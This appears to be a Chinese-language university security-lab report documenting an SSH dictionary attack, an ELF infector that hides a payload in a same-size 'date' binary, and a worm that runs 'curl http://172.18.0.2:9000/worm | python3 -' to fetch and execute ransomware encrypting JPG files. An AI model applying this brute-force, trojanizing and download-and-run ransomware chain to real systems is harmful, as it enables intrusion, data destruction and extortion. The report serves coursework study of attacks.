# CSC Project 3 實作報告

## 階段一：字典攻擊（`crack_attack.py`）

### 目標

從 `/app/victim.dat` 讀取字串，以排列組合產生候選密碼，對 Victim（`172.18.0.3:22`）使用者 `csc2026` 進行 SSH 字典攻擊；成功後執行 `infector` 產生感染版 `date`，並上傳至 Victim 的 `/app/date`。

### 輸入資料：`victim.dat`

共 8 個字串（每行一詞，無分隔符串接）：

| 順序 | 字串 |
|------|------|
| 1 | csc |
| 2 | chiyuli |
| 3 | loves |
| 4 | nems |
| 5 | badminton |
| 6 | nycu |
| 7 | 2026 |
| 8 | cs |

Dockerfile 預設 SSH 密碼為 **`csc2026`**，即 **`csc` + `2026`** 兩片段直接串接，屬於 2 片段排列之一。

### 密碼產生策略

1. 使用 `itertools.permutations(words, r)`，`r` 為 1～8（取決於字串個數）。
2. **嘗試順序**：先 `r=2`，再 `r=1`，再 `r=3`…`r=8`（2 片段最可能命中實驗密碼）。
3. 每個排列以 `"".join(perm)` 串成密碼（**不加分隔符**）。
4. 當 `r=2` 且詞庫含 `csc`、`2026` 時，**優先**嘗試 `csc2026`、`2026csc`，其餘 2 片段排列再接續。

### SSH 連線與驗證

| 項目 | 設定 |
|------|------|
| 目標 | `172.18.0.3:22` |
| 使用者 | `csc2026` |
| 函式庫 | Paramiko |

**環境變數**（容器內自訂 OpenSSL 3.4 與系統 `cryptography` 共存）：

```python
os.environ.setdefault("CRYPTOGRAPHY_OPENSSL_NO_LEGACY", "1")
```

**認證方式**：不使用 `SSHClient.connect()`（會先嘗試公鑰等方式，易觸發連線限流），改為：

```text
socket → Transport.start_client() → Transport.auth_password()
```

僅進行密碼認證。

**`try_password` 行為**：

- `AuthenticationException` → 密碼錯誤，試下一組。
- `SSHException`、banner/EOF、timeout 等 → **連線問題**，最多重試 5 次（間隔遞增），不視為密碼錯誤。
- 每次嘗試後 `sleep(1.0)`，避免 Victim `MaxStartups` 導致「密碼正確卻握手失敗」。

**`wait_ssh`**：在開始爆破前等待 port 22 可連，並處理 banner 含 `Exceeded MaxStartups` 時延後重試。

### 成功後流程（銜接階段二）

1. 以找到的密碼呼叫 `/app/infector`，產生 `/app/date.infected`（須與原始 `/app/date` **位元組數相同**）。
2. 透過 SFTP 上傳至 Victim `/app/date`（見下方上傳修正）。
3. 刪除本機暫存 `date.infected`。

### 執行方式

```bash
# Attacker 容器內
./crack_attack <Victim IP> <Attacker IP> <Attacker port>

# 範例
./crack_attack 172.18.0.3 172.18.0.2 9000
```

Makefile 會由 `crack_attack.py` 產生可執行檔 `./crack_attack`。

### 成功輸出範例

```text
[crack_attack] checking victim SSH …
[crack_attack] victim SSH is up, starting dictionary attack (password-only auth)
  [1] trying: csc2026
[crack_attack] *** password found: csc2026 (attempt #1) ***
[crack_attack] running infector …
infector: wrote /app/date.infected (133480 bytes), ...
[crack_attack] infected date: 133480 bytes (matches original)
[crack_attack] uploading to victim …
[crack_attack] done — /app/date replaced on victim
```

---

## 階段一開發過程：問題與修改摘要

為使 `crack_attack` **端到端**跑通（含 infector 與上傳），除 `crack_attack.py` 外亦修正下列項目。

### 1. `crack_attack.py`（本階段核心）

| 問題 | 原因 | 修改 |
|------|------|------|
| 試到 `csc2026` 仍繼續猜 | 連線/banner 失敗被當成密碼錯；連線過快觸發 `MaxStartups` | `Transport.auth_password`、重試、每次間隔 1s、優先試 `csc2026` |
| 手動 `python3 -c` 無法 import paramiko | 未設定 `CRYPTOGRAPHY_OPENSSL_NO_LEGACY` | 腳本開頭 `setdefault` |
| 上傳後 `sudo: command not found` | Victim 未安裝 sudo | 改 SFTP `chmod`，不用 sudo |
| SFTP `chmod` Permission denied | 覆寫 root 擁有的 `/app/date`，無法改 mode | 先 `remove` 舊檔 → 上傳 `.upload` → `chmod` → `rename` 為 `date` |

### 2. `stub.c` / `infector.c`（支援 infector 步驟）

| 問題 | 修改 |
|------|------|
| `infector` 連結失敗 `compress2` | `Makefile` 中 `infector` 加上 `-lz` |
| `host marker not found in stub` | `HOST_MARK` 由 50 字元改為 **48 字元**，與 `__csc_host[48]` 一致；`memmem` 改用 `HOST_MARK_LEN` |
| `memfd_create` 警告 | Linux 下 `#include <sys/mman.h>` |

### 3. `docker-compose.yml`

| 問題 | 修改 |
|------|------|
| `image already exists`（h1/h2 同時 build） | 僅 `h1` 保留 `build:`，`h2` 共用映像 |
| SSH 連線過多 | Victim 啟動時追加 `MaxStartups 100:30:200` |

### 4. 部署注意

修改原始碼後需同步至 **attacker 容器** 並重編（範例）：

```bash
docker cp crack_attack.py attacker:/app/crack_attack.py
docker cp crack_attack attacker:/app/crack_attack
docker cp stub.c attacker:/app/stub.c
docker cp infector.c attacker:/app/infector.c
docker exec attacker bash -c 'cd /app && rm -f stub.bin infector && make stub.bin infector'
```

`docker cp` **一次只能複製一個檔案**，不可寫成 `docker cp a b container:/path/`。

---

## 階段一程式結構（`crack_attack.py`）

| 函式 | 職責 |
|------|------|
| `load_words` | 讀取 `victim.dat` |
| `iter_candidate_passwords` | 依 r 順序與優先序產生候選密碼 |
| `wait_ssh` | 等待 Victim SSH 就緒 |
| `_auth_password_transport` | 僅密碼之 SSH Transport |
| `try_password` | 嘗試單一密碼（含重試） |
| `upload_infected_date` | SFTP 替換 `/app/date` |
| `main` | 串接：爆破 → infector → 上傳 |

---

## 階段二：二進制感染（`infector.c` + `stub.c`）

### 目標

感染 Victim 的 `/app/date` ELF，**維持檔案大小不變**，檔案尾端 512 bytes 為 Dilithium3 簽名；執行時驗簽、解壓並執行原始 `date`，同時背景觸發蠕蟲。

### 感染後檔案布局

```text
[stub ELF][24-byte header][zlib(原始 date)][zero padding][Dilithium3 簽名]
|<-------- meta_off -------->|<-- comp_len -->|              |<-- 最後 ≥512B -->|
```

| 欄位 | 說明 |
|------|------|
| `MAGIC` | `CSC3PROJ01`（10 bytes） |
| header +12 | `meta_off`（stub ELF 結尾 offset） |
| header +16 | `comp_len`（zlib 壓縮後長度） |
| header +20 | `sig_len`（簽名總長，≥ 512） |
| 簽名位置 | `out[S - sig_len .. S-1]`，故**最後 512 bytes 必為簽名尾端** |

總大小 `S = orig_len`（與原始 `date` 相同）。

### `infector.c`（Attacker 端打包）

1. 讀取 `stub.bin`、原始 `/app/date`。
2. `patch_markers`：將 stub 內 `HOST____...`、`PORT____` 替換為 attacker IP / port。
3. `compress2`（zlib）壓縮原始 date。
4. `openssl pkeyutl -sign` + **oqsprovider** 對壓縮資料簽名（`host.key`）。
5. 組裝輸出：stub + header + compressed + padding + signature，寫入 `date.infected`。

### `stub.c`（Victim 端執行）

執行順序（`main`）：

1. `mmap(/proc/self/exe)` 讀取自身（感染後的 `date`）。
2. 搜尋 `CSC3PROJ01` header，解析 `comp_len`、`sig_len`。
3. **`verify_openssl_memfd`**：以 `/app/certs/host.pub.pem` 驗證 Dilithium3 簽名。
4. **`uncompress`** 還原原始 date 至記憶體。
5. **`spawn_worm()`**：背景 fork，下載並執行 ransomware（階段三、四）。
6. **`fexecve(memfd)`**：執行解壓後的原始 `date`（使用者仍看到正常日期輸出）。

### 簽名／驗簽方式

使用 **OpenSSL 3 + oqs-provider**（非 liboqs `OQS_SIG_dilithium_3` C API）：

| 階段 | 指令 |
|------|------|
| 簽名（infector） | `openssl pkeyutl -sign -rawin -provider oqsprovider ...` |
| 驗簽（stub） | `openssl pkeyutl -verify -rawin -pubin -inkey host.pub.pem ...` |

### 階段二驗證結果

```text
# victim 執行感染後的 date
/app/date
Signature Verified Successfully
Fri May 15 13:04:21 UTC 2026

# crack_attack 輸出
infector: wrote /app/date.infected (133480 bytes), sig_len=3293 comp_len=45366 ...
[crack_attack] infected date: 133480 bytes (matches original)
```

### 階段二：問題與修改

| 問題 | 原因 | 修改 |
|------|------|------|
| `host marker not found in stub` | `HOST_MARK` 字串 50 字元，`__csc_host[48]` 被截斷 | 改為 **48 字元**；`memmem` 用 `HOST_MARK_LEN` |
| `infector` 連結失敗 `compress2` | 未連 zlib | `Makefile`：`infector` 加 `-lz` |
| `oqsprovider` 找不到 | `OPENSSL_MODULES` 指向錯誤路徑 | stub child 內 `setenv`，優先 `/usr/local/lib/ossl-modules` |
| `Can't open /proc/self/fd/3` | `memfd_create` 使用 `MFD_CLOEXEC`，exec 後 fd 關閉 | 驗簽用 memfd 改為 **flags=0**（不用 CLOEXEC） |
| `spawn_worm` 無效果 | stdin 被 dup 到 `/dev/null`；`exec curl \| exec python3` 語法錯誤 | 只關 stdout/stderr；改為 `curl ... \| python3 -` |

---

## 階段三：KEM 金鑰交換（`ransomware.py` 前半）

### 目標

透過遠端 Kyber-512 伺服器交換金鑰，動態取得 AES-128-CBC 的 **key** 與 **iv**（不可硬編碼）。

### API 流程（`kem_fetch_key_iv`）

```text
GET  {KEM_BASE}/kem/public-key     → session_id, public_key (base64)
Kyber512.encaps(pk)                → shared_secret, ciphertext
POST {KEM_BASE}/kem/decapsulate    → JSON { "key": "<hex>", "iv": "<hex>" }
```

- 預設 `KEM_BASE = http://140.113.207.249:8080`
- 使用 `urllib.request`（容器無 `requests`）
- Kyber：`from kyber_py.kyber import Kyber512`（fallback `ML_KEM_512`）
- key / iv 解析後裁切為 **16 bytes**（AES-128）

### 觸發方式

Victim 執行 `/app/date` → stub `spawn_worm()` →

```text
curl http://172.18.0.2:9000/worm | python3 -
```

`attack_server` 回傳 `ransomware.py`，並在開頭注入 `CSC_LOG_URL` 指向 attacker 的 `/log`。

### 階段三驗證結果

```text
curl -s http://172.18.0.2:9000/worm | python3 -
KEY_SERVER_LOG key=48e24cccea8693a62251a477e6a46e8e iv=3563f4a3de78fac30000000000000000
```

Attacker 端 `attack_server` 亦會收到相同 `KEY_SERVER_LOG`（POST `/log`）。

---

## 階段四：檔案加密與勒索 Banner（`ransomware.py` 後半）

### 目標

加密 `/app/Pictures/*.jpg`，並印出 `/app/banner` 勒索 ASCII 圖。

### 實作（`encrypt_jpgs` + `show_banner`）

1. `glob.glob("/app/Pictures/*.jpg")` 列舉所有 jpg。
2. 以 **`openssl enc -aes-128-cbc`** 就地加密（寫入 `.tmp` 再 `os.replace`）。
3. `show_banner()` 讀取 `/app/banner` 輸出至 stdout。

`aes-tool.c` 亦已使用 `EVP_aes_128_cbc()`（與 spec 一致）；ransomware 目前採 **方式 B（openssl 子行程）**。

### `attack_server.py`

| 路徑 | 行為 |
|------|------|
| `GET /worm` | 回傳 preamble + `ransomware.py` |
| `POST /log` | 接收並印出 `key`、`iv` |

啟動：`./attack_server 9000`（須在 **attacker** 容器，與 `crack_attack` 第三參數 port 一致）。

### 階段四驗證結果

| 檢查 | 加密前 | 執行 `/app/date` 後 |
|------|--------|---------------------|
| `md5sum /app/Pictures/sample.jpg` | `851b6d6724cebd44b659e331d46081f2` | `82657f608dd1446834d1d55f4911c036` |

hash 改變 → **jpg 已成功加密**；手動 `curl \| python3` 時亦會印出 Give me Ransom banner。

---

## 完整攻擊鏈與測試步驟

### 環境說明

- **attacker**、**victim** 共用映像 `csc2026-project3`，`/app` 內檔案相同屬正常。
- victim 啟動時會刪除 `victim.dat`、停用 `/usr/bin/date`。
- 網路：attacker `172.18.0.2`，victim `172.18.0.3`。

### 操作順序

> 原始 `Dockerfile` 僅 `COPY` `Pictures`、`victim.dat`、`certs`、`aes-tool.c`，**不會**自動帶入 `Makefile`、各階段程式與 `banner`。以下在 host 的 `template/` 目錄執行 `docker cp` 與容器內 `make`（`docker cp` **一次只能複製一個檔案**）。

```bash
# 0. 在 host 進入專案目錄
cd template

# 1. 啟動環境
docker compose up -d

# 2. 將會用到的原始碼與資源複製進 attacker 容器
docker cp Makefile attacker:/app/Makefile
docker cp crack_attack.py attacker:/app/crack_attack.py
docker cp attack_server.py attacker:/app/attack_server.py
docker cp ransomware.py attacker:/app/ransomware.py
docker cp stub.c attacker:/app/stub.c
docker cp infector.c attacker:/app/infector.c
docker cp banner attacker:/app/banner

# 3. 在 attacker 內編譯（產生 crack_attack、attack_server、stub.bin、infector、aes-tool）
docker exec attacker bash -c 'cd /app && make clean && make'

# 4. 產生 Dilithium 公鑰（stub 驗簽用）；attacker / victim 各做一次
docker exec attacker bash -c '\
  export OPENSSL_MODULES=/usr/local/lib/ossl-modules \
         OPENSSL_CONF=/usr/local/ssl/openssl.cnf && \
  openssl pkey -provider default -provider oqsprovider \
    -in /app/certs/host.key -pubout -out /app/certs/host.pub.pem'
docker exec victim bash -c '\
  export OPENSSL_MODULES=/usr/local/lib/ossl-modules \
         OPENSSL_CONF=/usr/local/ssl/openssl.cnf && \
  openssl pkey -provider default -provider oqsprovider \
    -in /app/certs/host.key -pubout -out /app/certs/host.pub.pem'

# 5. Attacker：啟動 worm 伺服器（背景跑，方便看 log）
docker exec -it attacker bash
cd /app && ./attack_server 9000 &

# 6. Victim（另開終端）：記錄原始 date 大小（感染前可能尚無 /app/date，以 infector 用的 /usr/bin/date 為準）
docker exec victim stat -c '%s' /usr/bin/date
# 範例輸出：133480

# 7. Attacker（步驟 5 同一終端）：字典攻擊 + 感染 + 上傳
./crack_attack 172.18.0.3 172.18.0.2 9000

# 8. Victim：確認感染後 /app/date 大小與原始 date 相同
docker exec victim stat -c '%s' /app/date
docker exec victim stat -c '%s' /usr/bin/date
# 兩者 bytes 應一致（如 133480）
docker exec victim ls -la /app/date
docker exec victim ls /app/

# 9. Victim：執行感染後的 date（觸發全鏈）
docker exec -it victim bash
/app/date
# 預期輸出：
#   Signature Verified Successfully
#   Fri May 16 ...（原始 date）
#   KEY_SERVER_LOG key=... iv=...
#   <Give me Ransom banner>

# 10. 驗證加密
md5sum /app/Pictures/*.jpg    # hash 應與原始不同
xxd /app/Pictures/sample.jpg | head -1   # 不再是 FFD8FF（若目錄內有 sample.jpg）

# 11. 回到 Attacker 終端，檢查 KEY_SERVER_LOG
#     attack_server 應已印出：
#     KEY_SERVER_LOG key=<hex> iv=<hex>
#     （此 log 出現在 attacker 容器的終端機內）

# 12. 用 attacker 上看到的 key/iv 驗證可解密
docker exec victim openssl enc -d -aes-128-cbc \
  -K <key_hex> -iv <iv_hex> \
  -in /app/Pictures/sample.jpg -out /tmp/dec.jpg
docker exec victim xxd /tmp/dec.jpg | head -1
# 解密後應看到 JPEG magic: ff d8 ff
```

### 預期結果

1. `crack_attack`：`password found: csc2026` → `done — /app/date replaced on victim`
2. `/app/date`（victim 終端）：`Signature Verified Successfully` + 正常 date 輸出 + **Give me Ransom banner**
3. `sample.jpg` md5 **與原始不同**（已加密）
4. **attacker 終端**的 `attack_server` 印出 `KEY_SERVER_LOG key=... iv=...`
5. 用該 key/iv 可成功解密 jpg（還原為 FFD8FF 開頭）

### 原始碼更新後同步（單檔複製）

修改程式後，只需複製有變更的檔案並重新編譯對應目標（範例：改 `stub.c` / `infector.c`）：

```bash
cd template
docker cp stub.c attacker:/app/stub.c
docker cp infector.c attacker:/app/infector.c
docker cp crack_attack.py attacker:/app/crack_attack.py
docker cp attack_server.py attacker:/app/attack_server.py
docker cp ransomware.py attacker:/app/ransomware.py
docker exec attacker bash -c 'cd /app && rm -f stub.bin infector crack_attack attack_server && make stub.bin infector crack_attack attack_server'
docker exec attacker ./crack_attack 172.18.0.3 172.18.0.2 9000
```

若改動較多，可重跑「操作順序」步驟 2～3 的完整 `docker cp` 與 `make clean && make`。

---

## 程式檔案總覽

| 檔案 | 階段 | 職責 |
|------|------|------|
| `crack_attack.py` | 一 | SSH 字典攻擊、呼叫 infector、SFTP 上傳 |
| `infector.c` | 二 | 組裝感染版 date（zlib + Dilithium3 簽名） |
| `stub.c` | 二～四 | 驗簽、解壓、spawn worm、執行原始 date |
| `ransomware.py` | 三～四 | KEM 交換、AES 加密 jpg、顯示 banner |
| `attack_server.py` | 三～四 | 提供 `/worm`、`/log` HTTP 服務 |
| `aes-tool.c` | 四（輔助） | AES-128-CBC 加解密工具 |
| `Makefile` | 建置 | `stub.bin`、`infector`、腳本包裝 |
